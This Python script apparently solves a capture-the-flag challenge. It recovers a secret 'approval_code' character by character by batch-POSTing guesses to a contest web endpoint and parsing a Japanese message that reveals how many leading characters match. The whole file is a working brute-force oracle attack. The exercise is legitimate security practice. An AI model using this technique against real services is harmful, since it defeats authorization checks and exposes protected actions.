import json,subprocess,sys,re,string
R=sys.argv[1];U='http://web-04.ctfd.contest/internal/dispatch-6504f666'
cs=string.ascii_letters+string.digits+'_-{}'
known=''
for pos in range(64):
    reqs=[{"url":U,"method":"POST","form":{"approval_code":known+c,"to":"x","level":"極秘"}} for c in cs]
    open('/tmp/x','w') if False else None
    p='.metis-state/work/u25-28-batch.json';json.dump(reqs,open(p,'w'),ensure_ascii=False)
    out=json.loads(subprocess.run(['.venv/bin/metis','web','request',R,'--batch',p],capture_output=True,text=True).stdout)
    best=None
    for c,r in zip(cs,out['responses']):
        b=r.get('body') or ''
        if r.get('status')==200 or 'FLAG' in b: print('DONE',known+c,b[:300]);sys.exit()
        m=re.search(r'先頭 (\d+) 文字',b)
        if m and int(m.group(1))>len(known): best=c;break
    if best is None: print('stuck',known,out['responses'][0].get('body','')[:200]);sys.exit()
    known+=best;print(known,flush=True)
